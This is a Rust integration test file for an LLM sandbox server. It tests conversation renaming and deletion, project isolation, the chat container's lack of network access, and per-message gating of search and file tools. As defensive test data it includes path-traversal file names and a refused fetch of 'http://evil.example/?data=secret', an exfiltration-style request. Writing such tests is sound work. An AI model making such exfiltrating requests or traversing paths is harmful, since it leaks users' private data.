    );
    let (s, _, _) = call(&e.app, post("/api/projects/none/reset", json!({}))).await;
    assert_eq!(s, StatusCode::NOT_FOUND);
    let (s, _, _) = call(&e.app, get("/api/projects/none/system", Some(&e.key))).await;
    assert_eq!(s, StatusCode::NOT_FOUND);

    // Renamed: its system is saved and takes the new name. Deleted: its image goes too.
    std::fs::remove_file(dir.join("commit-fails")).unwrap();
    let before = changes().len();
    let (s, _, body) = call(
        &e.app,
        post("/api/projects/demo/rename", json!({"name": "next"})),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(
        changes()[before..],
        [
            "commit llm-box-project:demo",
            "rm",
            "tag llm-box-project:demo llm-box-project:next",
            "rmi llm-box-project:demo"
        ]
    );
    let delete = Request::delete("/api/projects/next")
        .header("authorization", format!("Bearer {}", e.key))
        .body(Body::empty())
        .unwrap();
    let (s, _, body) = call(&e.app, delete).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{body}");
    assert_eq!(changes().last().unwrap(), "rmi llm-box-project:next");
    assert!(e.app.store.list().unwrap().is_empty());
}

mod backup;

#[tokio::test]
async fn a_project_s_conversations_are_named_and_deleted_like_the_chats() {
    let e = env().await;
    for p in ["site", "other"] {
        e.app.store.create(p, Settings::default()).unwrap();
    }
    let addr = serve(e.app.clone()).await;
    let file = "2026-01-01T10-00-00-000Z_a.jsonl";
    let theirs = "2026-01-02T10-00-00-000Z_b.jsonl";
    let record =
        r#"{"type":"message","id":"0a0b0c0d","message":{"role":"user","content":"hello"}}"#;
    let sessions = |space: &str| e.app.store.agent_dir(space).join("sessions");
    for (space, f) in [("site", file), ("other", theirs), (CHAT, theirs)] {
        std::fs::create_dir_all(sessions(space)).unwrap();
        std::fs::write(sessions(space).join(f), record).unwrap();
    }
    let at = |project: &str, f: &str| format!("/api/projects/{project}/sessions/{f}");
    let rename = |uri: &str, to: &str| send_json("PATCH", uri, &e.key, json!({"name": to}));
    let delete = |uri: &str| send_json("DELETE", uri, &e.key, json!({}));
    let (app, key) = (&e.app, &e.key);
    let listed = |project: &'static str| async move {
        let uri = format!("/api/projects/{project}/sessions");
        let (_, _, body) = call(app, get(&uri, Some(key))).await;
        serde_json::from_str::<Value>(&body).unwrap()
    };
    let one = at("site", file);

    // Named: the list says it; a name that is none is refused.
    let (s, _, body) = call(&e.app, rename(&one, "  Greetings\n")).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(listed("site").await[0]["name"], "Greetings");
    for bad in ["", "  ", &"x".repeat(121)] {
        assert_eq!(
            call(&e.app, rename(&one, bad)).await.0,
            StatusCode::BAD_REQUEST
        );
    }
    // Not without the key, and no permission of the projects' own stands in the way.
    for req in [rename(&one, "x"), delete(&one)] {
        let mut req = req;
        req.headers_mut().remove("authorization");
        assert_eq!(call(&e.app, req).await.0, StatusCode::UNAUTHORIZED);
    }
    permit(&e, "rename = off\ndelete = off\n");
    let (s, _, body) = call(&e.app, rename(&one, "Still mine")).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    permit(&e, "");

    // Only a conversation of that project: no file name leaves its folder, another project's
    // conversation and a chat are not reached, and neither is anything through a project
    // that is none (the chat space among them).
    std::fs::write(e.app.store.agent_dir("site").join("settings.jsonl"), "x").unwrap();
    for (project, f) in [
        ("site", "..%2Fsettings.jsonl"),
        (
            "site",
            "..%2F..%2F..%2Fother%2Fpi-agent%2Fsessions%2F2026-01-02T10-00-00-000Z_b.jsonl",
        ),
        ("site", ".."),
        ("site", "x.txt"),
        ("site", "missing.jsonl"),
        ("site", theirs),
        (CHAT, theirs),
        ("none", file),
        ("..", file),
    ] {
        let uri = at(project, f);
        let (s, _, body) = call(&e.app, rename(&uri, "x")).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "PATCH {uri}: {body}");
        let (s, _, body) = call(&e.app, delete(&uri)).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "DELETE {uri}: {body}");
    }
    assert!(
        e.app
            .store
            .agent_dir("site")
            .join("settings.jsonl")
            .exists()
    );
    for space in ["other", CHAT] {
        assert_eq!(
            std::fs::read_to_string(sessions(space).join(theirs)).unwrap(),
            record,
            "{space}"
        );
    }

    // One that an agent holds: that agent names it, and leaves it when it is deleted; at
    // work, it is not deleted.
    let mut a = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;
    say(
        &mut a,
        &json!({"id": "o1", "type": "llmbox_open", "chat": file}).to_string(),
    )
    .await;
    next_text(&mut a, |v| v["type"] == "llmbox_opened").await;
    let (s, _, _) = call(&e.app, rename(&one, "By the agent")).await;
    assert_eq!(s, StatusCode::OK);
    let named = next_text(&mut a, |v| v["got"]["type"] == "set_session_name").await;
    assert_eq!(named["got"]["name"], "By the agent");
    say(&mut a, r#"{"id":"w1","type":"prompt","message":"go"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_start").await;
    let (s, _, body) = call(&e.app, delete(&one)).await;
    assert_eq!(s, StatusCode::CONFLICT, "{body}");
    assert!(body.starts_with("This conversation is working"), "{body}");
    assert!(sessions("site").join(file).exists());
    say(&mut a, r#"{"id":"w2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    let (s, _, body) = call(&e.app, delete(&one)).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{body}");
    next_text(&mut a, |v| v["got"]["type"] == "new_session").await;
    assert_eq!(listed("site").await, json!([]));
    assert!(!sessions("site").join(file).exists());
    assert_eq!(listed("other").await.as_array().unwrap().len(), 1);
}

/// Every address of a project, asked for the name of the chat space.
fn project_addresses(key: &str, name: &str) -> Vec<Request<Body>> {
    let at = |rest: &str| format!("/api/projects/{name}{rest}");
    let post = |rest: &str, body: Value| send_json("POST", &at(rest), key, body);
    vec![
        send_json("PATCH", &at(""), key, json!({"internet": true})),
        send_json("PATCH", &at(""), key, json!({"limits": {"cpus": 1}})),
        send_json(
            "PATCH",
            &at(""),
            key,
            json!({"addresses": ["192.168.1.40:631"]}),
        ),
        send_json("DELETE", &at(""), key, json!({})),
        post("/start", json!({})),
        post("/stop", json!({})),
        post("/reset", json!({})),
        get(&at("/system"), Some(key)),
        get(&at("/files"), Some(key)),
        get(&at("/sessions"), Some(key)),
        get(&at("/view"), Some(key)),
        get(&at("/use"), Some(key)),
        get(&at("/backup"), Some(key)),
        post("/rename", json!({"name": "talk"})),
    ]
}

#[tokio::test]
async fn the_chat_space_is_no_project() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    // Its agent runs: its folders are there, with a conversation.
    let mut a = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    let hello = next_text(&mut a, |v| v["type"] == "hello").await;
    let work = e.app.store.state_dir(CHAT).join("work");
    assert_eq!(hello["cwd"], work.to_str().unwrap());
    assert!(work.is_dir() && !e.app.store.root.join(CHAT).exists());
    std::fs::write(work.join("note.txt"), "x").unwrap();

    let (s, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    let list: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(s, StatusCode::OK);
    assert_eq!(list.as_array().unwrap().len(), 1, "{body}");
    assert_eq!(list[0]["name"], "site");

    // No project takes its name: not a new one, not a renamed one, not a restored one.
    let (s, _, body) = call(
        &e.app,
        send_json("POST", "/api/projects", &e.key, json!({"name": CHAT})),
    )
    .await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{body}");
    let (s, _, body) = call(
        &e.app,
        send_json(
            "POST",
            "/api/projects/site/rename",
            &e.key,
            json!({"name": CHAT}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{body}");
    let (s, _, body) = call(
        &e.app,
        send_json(
            "POST",
            &format!("/api/restore?name={CHAT}"),
            &e.key,
            json!({}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::BAD_REQUEST, "{body}");
    assert!(
        body.starts_with("The name of the restored project:"),
        "{body}"
    );
    assert!(e.app.store.project_dir("site").is_ok());

    // What is asked of a project is refused for it: there is no such project.
    for req in project_addresses(&e.key, CHAT) {
        let what = format!("{} {}", req.method(), req.uri());
        let (s, _, body) = call(&e.app, req).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{what}: {body}");
    }
    // Its sockets are not those of a project either: no terminal, and its agent only at its own.
    for socket in ["agent", "terminal"] {
        let mut req = format!("ws://{addr}/api/projects/{CHAT}/{socket}")
            .into_client_request()
            .unwrap();
        req.headers_mut().insert(
            "authorization",
            format!("Bearer {}", e.key).parse().unwrap(),
        );
        match tokio_tungstenite::connect_async(req).await {
            Err(tungstenite::Error::Http(r)) => {
                assert_eq!(r.status(), StatusCode::NOT_FOUND, "{socket}")
            }
            other => panic!("{socket}: {:?}", other.map(|_| "opened")),
        }
    }
    let token = e.app.keys.view_token(CHAT);
    let (s, _, _) = call(&e.app, get(&format!("/view/{token}/{CHAT}/note.txt"), None)).await;
    assert_eq!(s, StatusCode::NOT_FOUND, "its folder is not served");
    // The same addresses do answer for a project (the list above is not refused by itself).
    for req in project_addresses(&e.key, "site") {
        let what = format!("{} {}", req.method(), req.uri());
        let (s, _, body) = call(&e.app, req).await;
        assert_ne!(s, StatusCode::NOT_FOUND, "{what}: {body}");
        if what.starts_with("DELETE") {
            e.app.store.create("site", Settings::default()).unwrap();
        }
    }
    // Nothing above stopped its agent or touched its folders.
    say(&mut a, r#"{"id":"c1","type":"get_state"}"#).await;
    next_text(&mut a, |v| v["got"]["id"] == "c1").await;
    assert!(work.join("note.txt").exists());
    assert!(!e.app.store.state_dir(CHAT).join("settings.json").exists());
}

#[tokio::test]
async fn the_chat_space_runs_pi_without_tools_and_keeps_its_conversations() {
    let e = env().await;
    // Without files and code either (`chatcode`), a chat's Pi has no tool at all.
    permit(&e, "chatcode = off\n");
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    let hello = next_text(&mut a, |v| v["type"] == "hello").await;
    let args = hello["args"].as_str().unwrap();
    for flag in [
        "--mode rpc",
        "--no-tools",
        "--no-extensions",
        "--no-mcp",
        "--no-skills",
        "--no-prompt-templates",
        "--no-context-files",
        "--no-approve",
    ] {
        assert!(args.contains(flag), "{flag} missing: {args}");
    }
    assert!(
        args.ends_with(&format!("--system-prompt {}", agent::CHAT_PROMPT)),
        "{args}"
    );
    assert!(agent::CHAT_PROMPT.len() < 250 && !agent::CHAT_PROMPT.contains('"'));
    assert!(
        hello["agent"]
            .as_str()
            .unwrap()
            .ends_with("/state/projects/_chat/pi-agent")
    );
    // A project's Pi keeps its tools and what it loads by itself.
    let mut p = ws(&addr, "/api/projects/site/agent", &e.key).await;
    let hello = next_text(&mut p, |v| v["type"] == "hello").await;
    let args = hello["args"].as_str().unwrap();
    assert!(
        args.contains("--mode rpc") && !args.contains("--no-") && !args.contains("--system-prompt"),
        "{args}"
    );

    // Its conversations are listed, named and deleted at its own addresses.
    let uri = "/api/chat/sessions";
    let (s, _, body) = call(&e.app, get(uri, Some(&e.key))).await;
    assert_eq!((s, body.as_str()), (StatusCode::OK, "[]"));
    assert_eq!(
        call(&e.app, get(uri, None)).await.0,
        StatusCode::UNAUTHORIZED
    );
    let dir = e.app.store.agent_dir(CHAT).join("sessions");
    std::fs::create_dir_all(&dir).unwrap();
    let file = "2026-01-01T10-00-00-000Z_a.jsonl";
    let record =
        r#"{"type":"message","id":"0a0b0c0d","message":{"role":"user","content":"hello"}}"#;
    std::fs::write(dir.join(file), record).unwrap();
    let listed = || async {
        let (_, _, body) = call(&e.app, get(uri, Some(&e.key))).await;
        serde_json::from_str::<Value>(&body).unwrap()
    };
    let l = listed().await;
    assert_eq!(
        (&l[0]["first"], &l[0]["file"]),
        (&json!("hello"), &json!(file))
    );
    assert_eq!(l[0]["name"], Value::Null);
    let one = format!("{uri}/{file}");
    let rename = |to: &str| send_json("PATCH", &one, &e.key, json!({"name": to}));
    let (s, _, body) = call(&e.app, rename("  Greetings\n")).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(listed().await[0]["name"], "Greetings");
    for bad in ["", "  ", &"x".repeat(121)] {
        assert_eq!(call(&e.app, rename(bad)).await.0, StatusCode::BAD_REQUEST);
    }
    for missing in [
        "2026-01-01T10-00-00-000Z_b.jsonl",
        "..%2Fsettings.json",
        "x.txt",
    ] {
        let at = format!("{uri}/{missing}");
        let (s, _, _) = call(
            &e.app,
            send_json("PATCH", &at, &e.key, json!({"name": "x"})),
        )
        .await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{missing}");
        let (s, _, _) = call(&e.app, send_json("DELETE", &at, &e.key, json!({}))).await;
        assert_eq!(s, StatusCode::NOT_FOUND, "{missing}");
    }
    // A project's conversations are not reached through the chat space's addresses.
    let theirs = e.app.store.agent_dir("site").join("sessions");
    std::fs::create_dir_all(&theirs).unwrap();
    std::fs::write(theirs.join(file), record).unwrap();

    // One that an agent holds: that agent names it, and leaves it when it is deleted; at
    // work, it is not deleted.
    say(
        &mut a,
        &json!({"id": "o1", "type": "llmbox_open", "chat": file}).to_string(),
    )
    .await;
    next_text(&mut a, |v| v["type"] == "llmbox_opened").await;
    let (s, _, _) = call(&e.app, rename("By the agent")).await;
    assert_eq!(s, StatusCode::OK);
    let named = next_text(&mut a, |v| v["got"]["type"] == "set_session_name").await;
    assert_eq!(named["got"]["name"], "By the agent");
    say(&mut a, r#"{"id":"w1","type":"prompt","message":"go"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_start").await;
    let delete = || send_json("DELETE", &one, &e.key, json!({}));
    let (s, _, body) = call(&e.app, delete()).await;
    assert_eq!(s, StatusCode::CONFLICT, "{body}");
    assert!(body.starts_with("This chat is working"), "{body}");
    say(&mut a, r#"{"id":"w2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    let (s, _, body) = call(&e.app, delete()).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{body}");
    next_text(&mut a, |v| v["got"]["type"] == "new_session").await;
    assert_eq!(listed().await, json!([]));
    assert!(!dir.join(file).exists() && theirs.join(file).exists());
}

#[tokio::test]
async fn the_chat_space_s_container_has_no_network_and_pi_no_tools_in_it() {
    let (e, dir) = env_podman().await;
    // Without files and code either (`chatcode`), a chat's Pi has no tool at all.
    permit(&e, "chatcode = off\n");
    // Whatever the box lets projects have.
    assert!(e.app.permissions.allows(Permission::Internet));
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    // The stand-in Podman runs nothing: Pi "ends" at once.
    next_text(&mut a, |v| {
        v["type"] == "llmbox_status" && v["pi"] == "exited"
    })
    .await;
    let log = std::fs::read_to_string(dir.join("log")).unwrap();
    let run = log.lines().find(|l| l.starts_with("run ")).expect(&log);
    assert!(run.contains("--name llmbox-_chat "), "{run}");
    assert!(run.contains("--network none "), "{run}");
    assert!(
        run.contains("--memory 2048m") && run.contains("--pids-limit 256"),
        "{run}"
    );
    let exec = log.lines().find(|l| l.starts_with("exec ")).expect(&log);
    assert!(exec.contains(" llmbox-_chat "), "{exec}");
    for flag in ["--no-tools", "--no-context-files", "--no-extensions"] {
        assert!(exec.contains(flag), "{flag} missing: {exec}");
    }
    let (_, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    assert_eq!(body, "[]");
}

/// Root's file that turns the online search on.
fn install_search(e: &Env) {
    std::fs::write(
        e._dir.path().join("search"),
        "image = docker.io/searxng/searxng:2026.1.1-abc\n",
    )
    .unwrap();
}

/// A chat of the page that holds a conversation file: its socket, Pi's options, the file.
async fn chat_with_a_file(e: &Env, addr: &str) -> (Ws, String, &'static str) {
    let file = "2026-01-01T10-00-00-000Z_a.jsonl";
    let dir = e.app.store.agent_dir(CHAT).join("sessions");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(file),
        r#"{"type":"message","id":"0a0b0c0d","message":{"role":"user","content":"hello"}}"#,
    )
    .unwrap();
    let mut a = ws(addr, "/api/chat/agent?chat=new", &e.key).await;
    let hello = next_text(&mut a, |v| v["type"] == "hello").await;
    say(
        &mut a,
        &json!({"id": "o1", "type": "llmbox_open", "chat": file}).to_string(),
    )
    .await;
    next_text(&mut a, |v| v["type"] == "llmbox_opened").await;
    (a, hello["args"].as_str().unwrap().to_string(), file)
}

async fn search_status(e: &Env) -> Value {
    let (s, _, body) = call(&e.app, get("/api/chat/search", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK);
    serde_json::from_str(&body).unwrap()
}

/// What the extension in the chat's container is answered.
async fn extension(e: &Env, path: &str, body: Value) -> Value {
    search::handle(&e.app, path, &body).await
}

#[tokio::test]
async fn without_root_s_word_no_chat_searches_online() {
    let e = env().await;
    // Without files and code either (`chatcode`), a chat's Pi has no tool at all.
    permit(&e, "chatcode = off\n");
    let addr = serve(e.app.clone()).await;
    let st = search_status(&e).await;
    assert_eq!(
        (&st["installed"], &st["offered"]),
        (&json!(false), &json!(false))
    );
    assert_eq!(
        call(&e.app, get("/api/chat/search", None)).await.0,
        StatusCode::UNAUTHORIZED
    );
    let (_a, args, file) = chat_with_a_file(&e, &addr).await;
    assert!(
        args.contains("--no-tools") && !args.contains("--extension") && !args.contains("web_"),
        "{args}"
    );
    assert!(!e.app.store.agent_dir(CHAT).join("llm-box/chat.ts").exists());
    // Whatever asks at the socket, and whatever the page sends with a message.
    let turn = extension(&e, "/turn", json!({"session": file})).await;
    assert_eq!(turn, json!({"search": false, "files": false}));
    let got = extension(&e, "/search", json!({"session": file, "query": "x"})).await;
    assert_eq!(got["error"], true);
    assert_eq!(got["text"], "Online search is not installed on this box.");
    let got = extension(
        &e,
        "/fetch",
        json!({"session": file, "url": "https://example.org/"}),
    )
    .await;
    assert_eq!(got["text"], "Online search is not installed on this box.");
}

#[tokio::test]
async fn an_installed_search_gives_a_chat_its_two_tools_message_by_message() {
    let e = env().await;
    install_search(&e);
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let st = search_status(&e).await;
    assert_eq!(
        (&st["installed"], &st["permitted"], &st["offered"]),
        (&json!(true), &json!(true), &json!(true))
    );
    assert_eq!(
        (&st["max_searches"], &st["max_pages"], &st["model_refusal"]),
        (&json!(3), &json!(4), &Value::Null)
    );
    let (mut a, args, file) = chat_with_a_file(&e, &addr).await;
    let agent_dir = e.app.store.agent_dir(CHAT);
    let ext = agent_dir.join("llm-box/chat.ts");
    assert!(
        args.contains(&format!(
            "--no-builtin-tools --extension {} --tools web_search,web_fetch,run_command,read_file,write_file,edit_file",
            ext.display()
        )),
        "{args}"
    );
    // Nothing else is loaded, and no other tool is named.
    for flag in ["--no-extensions", "--no-mcp", "--no-skills"] {
        assert!(args.contains(flag), "{flag} missing: {args}");
    }
    assert!(!args.contains("--no-tools"), "{args}");
    let text = std::fs::read_to_string(&ext).unwrap();
    assert!(text.contains("web_search") && text.contains("web_fetch"));
    // A project's Pi gets none of it.
    let mut p = ws(&addr, "/api/projects/site/agent", &e.key).await;
    let hello = next_text(&mut p, |v| v["type"] == "hello").await;
    let theirs = hello["args"].as_str().unwrap();
    assert!(
        !theirs.contains("search") && !theirs.contains("--extension"),
        "{theirs}"
    );

    // Before the first message nothing is on.
    let turn = || extension(&e, "/turn", json!({"session": file}));
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    // The switch travels with the message, and Pi is not shown it.
    say(
        &mut a,
        r#"{"id":"w1","type":"prompt","message":"see https://example.org/a","search":true}"#,
    )
    .await;
    let got = next_text(&mut a, |v| v["got"]["type"] == "prompt").await;
    assert_eq!(
        got["got"],
        json!({"id": "w1", "type": "prompt", "message": "see https://example.org/a"})
    );
    // The start of an answer counts its searches from none: Pi says it before any tool runs.
    next_text(&mut a, |v| v["type"] == "agent_start").await;
    let t = turn().await;
    assert_eq!(t["search"], true);
    assert_eq!(t["prompt"], search::PROMPT);
    // The search side does not answer (nothing listens): a sentence for the model, at once.
    let ask = |q: &str| extension(&e, "/search", json!({"session": file, "query": q}));
    let got = ask("rust").await;
    assert_eq!(got["error"], true);
    let said = got["text"].as_str().unwrap();
    assert!(
        said.starts_with(
            "The online search of this box did not work: the search side does not answer"
        ) && said.contains("Tell the user"),
        "{said}"
    );
    // With a search side: its results, numbered, and their addresses may be opened then.
    let reader = tokio::net::UnixListener::bind(e._dir.path().join("reader.sock")).unwrap();
    tokio::spawn(async move {
        loop {
            let (mut s, _) = reader.accept().await.unwrap();
            let mut buf = [0u8; 2048];
            let n = s.read(&mut buf).await.unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).into_owned();
            assert!(req.starts_with("POST /search "), "{req}");
            let body = json!({"results": [
                {"url": "https://www.rust-lang.org/", "title": "Rust", "content": "A language"},
                {"url": "http://192.168.1.1/admin", "title": "Router", "content": "local"},
            ]})
            .to_string();
            let answer = format!(
                "HTTP/1.0 200 OK\r\nContent-Length: {}\r\n\r\n{body}",
                body.len()
            );
            let _ = s.write_all(answer.as_bytes()).await;
        }
    });
    let got = ask("rust").await;
    assert_eq!(got["error"], false, "{got}");
    let said = got["text"].as_str().unwrap();
    assert!(said.contains("https://www.rust-lang.org/"), "{said}");
    // A result with a local address is not passed on.
    assert!(!said.contains("192.168.1.1"), "{said}");
    assert_eq!(got["details"]["sources"].as_array().unwrap().len(), 1);
    // The third search of the answer is the last (the one that failed counted).
    assert_eq!(ask("more").await["error"], false);
    let over = ask("again").await;
    assert!(
        over["text"]
            .as_str()
            .unwrap()
            .starts_with("No more searches for this answer (at most 3)"),
        "{over}"
    );
    // An address nobody gave is refused before any name is looked up.
    let got = extension(
        &e,
        "/fetch",
        json!({"session": file, "url": "http://evil.example/?data=secret"}),
    )
    .await;
    assert_eq!(got["error"], true);
    assert!(
        got["text"]
            .as_str()
            .unwrap()
            .starts_with("This address is not opened: the user did not write it"),
        "{got}"
    );
    // Another conversation's file gets nothing.
    let other = "2026-01-01T10-00-00-000Z_b.jsonl";
    assert_eq!(
        extension(&e, "/turn", json!({"session": other})).await,
        json!({"search": false, "files": false})
    );
    assert_eq!(
        extension(&e, "/turn", json!({"session": "../x"})).await,
        json!({"search": false, "files": false})
    );

    // The next message with the switch off: no tools, and a call is refused.
    say(&mut a, r#"{"id":"w2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    say(
        &mut a,
        r#"{"id":"w3","type":"prompt","message":"and now?","search":false}"#,
    )
    .await;
    next_text(&mut a, |v| v["got"]["id"] == "w3").await;
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    assert_eq!(
        ask("x").await["text"],
        "Online search is switched off for this message."
    );
    // A message that says nothing of the switch has it off.
    say(&mut a, r#"{"id":"w4","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    say(&mut a, r#"{"id":"w5","type":"prompt","message":"hm"}"#).await;
    next_text(&mut a, |v| v["got"]["id"] == "w5").await;
    assert_eq!(turn().await, json!({"search": false, "files": false}));
}

#[tokio::test]
async fn the_permission_closes_the_search_at_once() {
    let e = env().await;
    install_search(&e);
    let addr = serve(e.app.clone()).await;
    let (mut a, args, file) = chat_with_a_file(&e, &addr).await;
    assert!(args.contains("--tools web_search,web_fetch"), "{args}");
    say(
        &mut a,
        r#"{"id":"w1","type":"prompt","message":"go","search":true}"#,
    )
    .await;
    next_text(&mut a, |v| v["got"]["id"] == "w1").await;
    let turn = || extension(&e, "/turn", json!({"session": file}));
    assert_eq!(turn().await["search"], true);
    // Switched off while the chat is open and at work: the Pi that has the tools is refused.
    permit(&e, "search = off\n");
    let st = search_status(&e).await;
    assert_eq!(
        (&st["installed"], &st["permitted"], &st["offered"]),
        (&json!(true), &json!(false), &json!(false))
    );
    assert_eq!(allowed_now(&e).await["search"], false);
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    let got = extension(&e, "/search", json!({"session": file, "query": "x"})).await;
    assert_eq!(got["text"], "This box does not let chats search online.");
    say(&mut a, r#"{"id":"w2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    // A chat opened now runs a Pi without tools; the one from before is stopped.
    let mut b = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    let hello = next_text(&mut b, |v| v["type"] == "hello").await;
    let args = hello["args"].as_str().unwrap();
    assert!(
        args.contains("--tools run_command,read_file,write_file,edit_file ")
            && !args.contains("web_"),
        "{args}"
    );
    // A file that cannot be read closes everything, the search with it.
    permit(&e, "search = on\nnonsense\n");
    assert_eq!(search_status(&e).await["offered"], false);
    permit(&e, "terminal = off\n");
    assert_eq!(search_status(&e).await["offered"], true);
}

#[tokio::test]
async fn a_model_that_cannot_use_tools_does_not_search() {
    let e = env().await;
    install_search(&e);
    let model = |id: &str| {
        *e.router.models.lock().unwrap() = json!({"data": [{"id": id, "status": {"value": "loaded", "args": ["--ctx-size", "4096"]}}]});
        e.app.model.set(id).unwrap();
    };
    model("SmolLM3-3B");
    let addr = serve(e.app.clone()).await;
    let st = search_status(&e).await;
    assert_eq!(st["offered"], true);
    assert_eq!(
        st["model_refusal"],
        "SmolLM3-3B cannot use tools, so it cannot search: choose another model to search online"
    );
    let (mut a, _, file) = chat_with_a_file(&e, &addr).await;
    say(
        &mut a,
        r#"{"id":"w1","type":"prompt","message":"go","search":true}"#,
    )
    .await;
    next_text(&mut a, |v| v["got"]["id"] == "w1").await;
    assert_eq!(
        extension(&e, "/turn", json!({"session": file})).await,
        json!({"search": false, "files": false})
    );
    let got = extension(&e, "/search", json!({"session": file, "query": "x"})).await;
    assert!(
        got["text"]
            .as_str()
            .unwrap()
            .starts_with("SmolLM3-3B cannot use tools"),
        "{got}"
    );
    // With a model that can, the same chat searches at its next message.
    model("tiny");
    assert_eq!(search_status(&e).await["model_refusal"], Value::Null);
    assert_eq!(
        extension(&e, "/turn", json!({"session": file})).await["search"],
        true
    );
}

#[tokio::test]
async fn in_its_container_the_chat_s_pi_finds_the_search_at_a_socket_and_has_no_network() {
    let (e, dir) = env_podman().await;
    install_search(&e);
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/chat/agent?chat=new", &e.key).await;
    next_text(&mut a, |v| {
        v["type"] == "llmbox_status" && v["pi"] == "exited"
    })
    .await;
    let log = std::fs::read_to_string(dir.join("log")).unwrap();
    let run = log
        .lines()
        .find(|l| l.starts_with("run ") && l.contains("--name llmbox-_chat "))
        .expect(&log);
    assert!(run.contains("--network none "), "{run}");
    let exec = log.lines().find(|l| l.starts_with("exec ")).expect(&log);
    assert!(exec.contains(" llmbox-_chat "), "{exec}");
    assert!(
        exec.contains("LLMBOX_CHAT_SOCKET=") && exec.contains("/chat.sock"),
        "{exec}"
    );
    assert!(
        exec.contains("/llm-box/chat.ts --tools web_search,web_fetch,run_command,read_file,write_file,edit_file")
            && !exec.contains("--no-tools"),
        "{exec}"
    );
}

// ---------- Files and code in the chats ----------

/// The folder of the chat that `chat_with_a_file` opens.
const CHAT_ID: &str = "2026-01-01T10-00-00-000Z_a";

fn chat_folder(e: &Env, id: &str) -> std::path::PathBuf {
    chatfiles::root(&e.app.store).join(id)
}

async fn files_tool(e: &Env, file: &str, tool: &str, args: Value) -> Value {
    extension(
        e,
        "/tool",
        json!({"session": file, "tool": tool, "args": args}),
    )
    .await
}

/// A message with the switch "Files and code" as the page sends it.
async fn say_with_files(a: &mut Ws, id: &str, on: bool) {
    say(
        a,
        &json!({"id": id, "type": "prompt", "message": "go", "files": on}).to_string(),
    )
    .await;
    next_text(a, |v| v["got"]["id"] == id).await;
}

fn upload(e: &Env, file: &str, name: &str, body: Vec<u8>) -> Request<Body> {
    Request::builder()
        .method("POST")
        .uri(format!("/api/chat/files/{file}/upload?name={name}"))
        .header("authorization", format!("Bearer {}", e.key))
        .body(Body::from(body))
        .unwrap()
}

async fn chat_files(e: &Env, file: &str) -> Value {
    let (s, _, body) = call(
        &e.app,
        get(&format!("/api/chat/files/{file}"), Some(&e.key)),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    serde_json::from_str(&body).unwrap()
}

#[tokio::test]
async fn a_chat_works_in_its_folder_only_with_the_switch_the_permission_and_a_model_that_can() {
    let e = env().await;
    let addr = serve(e.app.clone()).await;
    let (s, _, body) = call(&e.app, get("/api/chat/files", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK);
    let st: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        (&st["permitted"], &st["model_refusal"]),
        (&json!(true), &Value::Null)
    );
    assert_eq!(
        call(&e.app, get("/api/chat/files", None)).await.0,
        StatusCode::UNAUTHORIZED
    );
    let (mut a, args, file) = chat_with_a_file(&e, &addr).await;
    // Pi's own tools are never there: the four of the chat are the server's, under names
    // that none of Pi's has, so that nothing of Pi's can stand in for one.
    assert!(
        args.contains("--no-builtin-tools")
            && args.contains("--tools run_command,read_file,write_file,edit_file "),
        "{args}"
    );
    for pi_s in ["read", "bash", "edit", "write", "grep", "find", "ls"] {
        assert!(chatfiles::TOOLS.split(',').all(|t| t != pi_s), "{pi_s}");
    }
    let turn = || extension(&e, "/turn", json!({"session": file}));
    let write = |path: &str, text: &str| {
        files_tool(
            &e,
            file,
            "write_file",
            json!({"path": path, "content": text}),
        )
    };
    // Before a message, and for a message sent with the switch off: no tool, no folder.
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    let got = write("notes.md", "one\n").await;
    assert_eq!(got["error"], true);
    assert_eq!(
        got["text"],
        "Files and code are switched off for this message."
    );
    say_with_files(&mut a, "w0", false).await;
    assert_eq!(turn().await, json!({"search": false, "files": false}));
    assert_eq!(write("notes.md", "one\n").await["error"], true);
